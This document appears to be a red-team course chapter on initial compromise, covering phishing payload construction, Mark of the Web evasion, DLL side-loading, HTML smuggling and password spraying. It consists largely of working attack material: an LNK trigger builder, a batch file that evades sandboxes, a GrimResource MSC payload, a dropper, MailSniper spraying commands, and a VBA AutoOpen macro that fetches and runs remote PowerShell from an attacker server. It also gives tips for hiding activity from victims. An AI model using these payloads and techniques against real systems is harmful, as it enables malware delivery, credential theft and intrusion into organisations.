# Initial Compromise


Initial compromise is the transition from external reconnaissance to an active foothold inside the target network. While options include exploiting public-facing services and supply-chain attacks, the most common vector for red team engagements is social engineering via phishing. This chapter covers the construction of phishing payloads using Mariusz Banach's taxonomy, payload delivery mechanisms, and how to establish an initial Beacon session.


---


## Phishing Taxonomy


Every phishing package can be decomposed into five components. Understanding this structure lets you mix and match elements to build novel infection chains that evade static detection.


| Component | Purpose | Examples |
| --- | --- | --- |
| **Delivery** | Gets the package to the victim | HTML smuggling, SVG smuggling, email attachment, site clone |
| **Container** | Bundles trigger, payload, and decoy into one file | ISO, IMG, ZIP, WIM |
| **Trigger** | File the victim interacts with (ideally a double-click) | LNK, BAT, MSC |
| **Payload** | Malicious code that executes on the victim machine | EXE, DLL, JS dropper, XLAM macro |
| **Decoy** | Benign content shown to the victim to maintain pretext | PDF, XLSX, image |


Modern infection chains stack these layers to defeat automated analysis. A real-world example: `HTML Smuggling => ISO => LNK => JS => .NET DLL => EXE`. Each layer adds complexity that slows both automated scanners and manual analysts.


---


## Mark of the Web (MotW)


Mark of the Web is a zone identifier stored as an NTFS alternate data stream (`Zone.Identifier`) on files downloaded from the Internet. Files tagged with MotW trigger additional security controls from SmartScreen, Office Protected View, and macro-block policies.


| ZoneId | Zone |
| --- | --- |
| `0` | Local computer |
| `1` | Local intranet |
| `2` | Trusted sites |
| `3` | Internet |
| `4` | Restricted sites |


```powershell
# Check MotW on a file
Get-Content -Stream Zone.Identifier .\downloaded_file.exe
```


MotW is critical to initial compromise because:

- Files with `ZoneId=3` (Internet) trigger SmartScreen reputation checks
- Office documents with MotW open in Protected View with macros disabled
- Microsoft blocks VBA macros entirely in Office documents downloaded from the Internet (since 2022)

Stripping MotW via an appropriate container is often a prerequisite for payload execution.


---


## Containers


Containers bundle trigger, payload, and decoy into a single deliverable file. The choice of container format directly affects whether MotW is propagated to the extracted contents.


| Format | Native Windows Support | MotW Propagation | Hidden File Support |
| --- | --- | --- | --- |
| ISO / IMG | Yes (auto-mount) | Not propagated to contents | Yes |
| ZIP | Yes (Explorer) | Propagated | No |
| WIM | Yes (DISM) | Not propagated | Yes |
| 7z / GZ / RAR | No (requires third-party tools) | Varies by tool | Varies |


ISO and IMG are the preferred container formats because they strip MotW from their contents and support hidden file attributes. When mounted, they appear as a new drive letter in Explorer.


```bash
# Pack files into an ISO using PackMyPayload
python3 PackMyPayload.py /path/to/payload /path/to/output.iso

# Pack multiple files with hidden attributes
python3 PackMyPayload.py -H decoy.xlsx,payload.xlam /mnt/c/Payloads/ /mnt/c/Payloads/package.img
```


Use the `-H` flag to hide all files except the trigger so the user only sees the LNK or BAT when they open the mounted drive.


---


## Triggers


The trigger is the file the victim interacts with after opening the container. It should require minimal user effort — ideally just a double-click.


### Batch Files


Batch files (`.bat`, `.cmd`) execute commands via `cmd.exe`. They can launch the payload, open a decoy document, and suppress visible output.


```bash
@echo off
start payload.exe
start decoy.pdf
exit
```


Add sandbox evasion by detecting whether the batch file was double-clicked (user execution) vs run from an existing shell (automated sandbox):


```bash
@echo off
echo %cmdcmdline% | find /i "%~f0" || exit
start payload.exe
start decoy.pdf
exit
```


The `%cmdcmdline%` variable contains the batch file path when double-clicked but only `C:\Windows\System32\cmd.exe` when executed from an existing shell. Automated sandboxes run scripts programmatically, so the payload never fires.


### Shell Links (LNK)


LNK files are binary shortcuts whose `.lnk` extension is hidden by Explorer even with "show file extensions" enabled. A file named `report.pdf.lnk` appears as `report.pdf`. Combined with a custom icon pulled from a legitimate application, LNK files are highly deceptive triggers.


```powershell
$wsh = New-Object -ComObject WScript.Shell
$lnk = $wsh.CreateShortcut("C:\Payloads\trigger.pdf.lnk")
$lnk.TargetPath = "%COMSPEC%"
$lnk.Arguments = "/C start payload.exe && start decoy.pdf"
$lnk.IconLocation = "C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe,13"
$lnk.Save()
```


For XLAM payloads, copy the add-in to XLSTART and open a decoy spreadsheet:


```powershell
$lnk.Arguments = "/C xcopy /H macros.xlam %APPDATA%\Microsoft\Excel\XLSTART\ && attrib -H %APPDATA%\Microsoft\Excel\XLSTART\macros.xlam && start sales.xlsx"
$lnk.IconLocation = "%ProgramFiles%\Microsoft Office\root\Office16\EXCEL.EXE,0"
```


### Microsoft Saved Console (MSC) — GrimResource


The GrimResource technique (discovered by Elastic) uses a crafted `.msc` file and an unpatched XSS vulnerability in `mmc.exe`. Because MMC is an auto-elevating binary, a local admin victim gets a UAC prompt and the payload runs at high integrity.


```xml
<?xml version='1.0'?>
<stylesheet xmlns="http://www.w3.org/1999/XSL/Transform"
  xmlns:ms="urn:schemas-microsoft-com:xslt"
  xmlns:user="placeholder" version="1.0">
  <output method="text"/>
  <ms:script implements-prefix="user" language="VBScript">
  <![CDATA[
    Set wshshell = CreateObject("WScript.Shell")
    wshshell.run "C:\\Windows\\System32\\cmd.exe"
  ]]></ms:script>
</stylesheet>
```


URL-encode the payload and inject it into the MSC template at the appropriate offset.


---


## DLL Side-Loading


DLL hijacking forces a legitimate application to load a malicious DLL by abusing the Windows DLL search order. DLL side-loading extends this by sourcing vulnerable application versions from the Windows Component Store (`C:\Windows\WinSxS`), where older unpatched binaries persist after Windows updates.


| Search Order | Location |
| --- | --- |
| 1 | Application directory |
| 2 | `C:\Windows\System32` |
| 3 | `C:\Windows\System` |
| 4 | `C:\Windows` |
| 5 | Current working directory |
| 6 | Directories in `PATH` |


```powershell
# Find vulnerable executables in WinSxS
ls -Path C:\Windows\WinSxS -Recurse -Filter ngentask.exe | Select -Expand FullName
```


Use Process Monitor to identify missing DLLs: filter by path ending in `.dll` and result `NAME NOT FOUND`. Drop a malicious DLL with the expected filename into the application directory.


---


## AppDomainManager Hijack


The AppDomainManager hijack forces any .NET Framework application to load a custom DLL without modifying the DLL search order. Write a class inheriting from `AppDomainManager` and direct the target application to load it via a `.config` file.


```csharp
using System;
using System.Windows.Forms;
namespace AppDomainHijack;
public sealed class DomainManager : AppDomainManager
{
  public override void InitializeNewDomain(AppDomainSetup appDomainInfo)
  {
    MessageBox.Show("Hello World", "Success");
  }
}
```


```xml
<configuration>
  <runtime>
    <appDomainManagerAssembly value="AppDomainHijack, Version=1.0.0.0, Culture=neutral, PublicKeyToken=null" />
    <appDomainManagerType value="AppDomainHijack.DomainManager" />
  </runtime>
</configuration>
```


Copy a .NET application from WinSxS, place the malicious DLL alongside it, and add the `.config` file.


---


## VBA Macros


VBA macros remain viable when MotW is stripped by the container. Use `AutoOpen` to trigger execution when the document opens.


```vba
Sub AutoOpen()
  Dim Shell As Object
  Set Shell = CreateObject("wscript.shell")
  Shell.Run "powershell.exe -nop -w hidden -c ""IEX ((new-object net.webclient).downloadstring('http://[team-server]/a'))"""
End Sub
```


- Remove metadata: `File > Info > Inspect Document > Remove All` next to Document Properties
- Save as Word 97-2003 (`.doc`) format — legacy format is more convincing than `.docm`
- Documents attached to internal email (via compromised Exchange) do not carry MotW


---


## Remote Template Injection


A benign `.docx` is sent to the victim. When opened, it fetches a remote template (`.dot`) containing a malicious macro from the attacker's server. The initial document appears clean to static analysis.


```bash
# Automate injection
python3 remoteinjector.py -w http://[team-server]/template.dot /path/to/document.docx
```


Manual method: open the `.docx` archive with 7-Zip, navigate to `word/_rels/settings.xml.rels`, and modify the `Target` attribute to point to the hosted template.


---


## Excel Add-In (XLAM)


An `.xlam` file is a macro-enabled Excel Add-In. Excel automatically loads add-ins placed in the `XLSTART` directory, which is a trusted location writable by standard users. This bypasses Protected View and MotW restrictions.


| Trusted Location | User-Writable |
| --- | --- |
| `%APPDATA%\Microsoft\Excel\XLSTART\` | Yes |
| `%APPDATA%\Microsoft\Templates\` | Yes |
| `%ProgramFiles%\Microsoft Office\root\Office16\XLSTART\` | No |


```vba
Private Sub Auto_Open()
  MsgBox "Hello World", vbOKOnly, "pwned"
End Sub
```


Save as `.xlam`, then copy to XLSTART:


```powershell
cp payload.xlam "$env:APPDATA\Microsoft\Excel\XLSTART\"
```


---


## Windows Installer (MSI)


MSI packages can execute arbitrary binaries via custom actions during the install process. Create a Setup Project in Visual Studio, add the payload as a file, and configure a Custom Action under the Install step to execute it.


---


## Droppers


A dropper delivers another program by extracting embedded resources or downloading them. Using a dropper instead of packaging the payload directly into the container adds a layer that complicates analysis.


```csharp
var assembly = Assembly.GetExecutingAssembly();
using (var rs = assembly.GetManifestResourceStream("MyDropper.http_x64.exe"))
{
  var path = Environment.GetFolderPath(Environment.SpecialFolder.CommonApplicationData);
  var newPath = Path.Combine(path, "MyLegitApp");
  Directory.CreateDirectory(newPath);
  var filePath = Path.Combine(newPath, "MyApp.exe");
  using (var fs = File.Create(filePath))
  {
    rs.CopyTo(fs);
  }
  Process.Start(filePath);
}
```


Serialize the DLL to JavaScript using GadgetToJScript:


```powershell
GadgetToJScript.exe -a MyDropper.dll -w js -b -o C:\Payloads\dropper
```


---


## HTML Smuggling


HTML smuggling embeds base64-encoded file content directly in an HTML page and uses JavaScript to decode and trigger a browser download at runtime. Network scanners only see HTML and JavaScript in transit.


```bash
# Base64-encode the container
base64 -w 0 package.iso > encoded.txt
```


Embed the encoded content in a JavaScript function that creates a Blob, generates an object URL, and triggers a download via a programmatic anchor click. Files downloaded via HTML smuggling still receive MotW, so pair with a container that strips it (ISO/IMG).


For additional obfuscation, use the Web Crypto API to AES-encrypt the embedded content and decrypt it client-side.


---


## SVG Smuggling


SVG smuggling packages the JavaScript inside an SVG file instead of HTML. Because SVG supports embedded `<script>` elements and browsers handle `.svg` as a default file type, standalone SVG files can trigger downloads when opened.


---


## Password Spraying


Password spraying tests a single common password against many accounts, staying below lockout thresholds. Against Exchange OWA, a timing attack can validate which usernames exist before spraying begins.


```powershell
# Import MailSniper and enumerate the target domain
Import-Module MailSniper.ps1
Invoke-DomainHarvestOWA -ExchHostname mail.[domain]

# Validate usernames via timing attack
Invoke-UsernameHarvestOWA -ExchHostname mail.[domain] -Domain [domain] -UserList .\possible.txt -OutFile .\valid.txt

# Spray a single password
Invoke-PasswordSprayOWA -ExchHostname mail.[domain] -UserList .\valid.txt -Password [password]

# Download the Global Address List with valid credentials
Get-GlobalAddressList -ExchHostname mail.[domain] -UserName [domain]\[user] -Password [password] -OutFile .\gal.txt
```


Spray one password per lockout window to avoid triggering account lockout policies.


---


## Internal Phishing


With valid credentials from password spraying or credential theft, send phishing emails from a compromised internal mailbox. Internal emails carry higher trust, bypass external email gateway filtering, and files attached to internal mail do not receive MotW.


---


## Code Signing


Code signing affects the trust model for technologies like SmartScreen. Files signed by a trusted authority produce fewer warnings. EV (Extended Validation) certificates make the publisher identity trusted by SmartScreen, removing "Unknown Publisher" warnings entirely.


| Certificate Type | Effect |
| --- | --- |
| Standard | Digital signature for integrity verification; still shows "Unknown Publisher" |
| EV (Extended Validation) | Publisher trusted by SmartScreen; removes all "Unknown Publisher" warnings |


---


## OPSEC Considerations


- Staging payloads in `C:\ProgramData` is less suspicious than `%TEMP%` or user home directories.
- ISO/IMG mounting creates a visible drive letter — use realistic volume labels.
- The remote template URL is visible in the document's XML — use a domain that matches the pretext.
- MSI installations create entries in Programs and Features — plan for cleanup.
- Spray one password per lockout window and target OWA/EWS/EAS endpoints that are least monitored.
- Delete sent items after internal phishing to reduce the chance the compromised user notices.
- Sending from a compromised mailbox is logged in Exchange — limit volume and timing to match normal behavior.
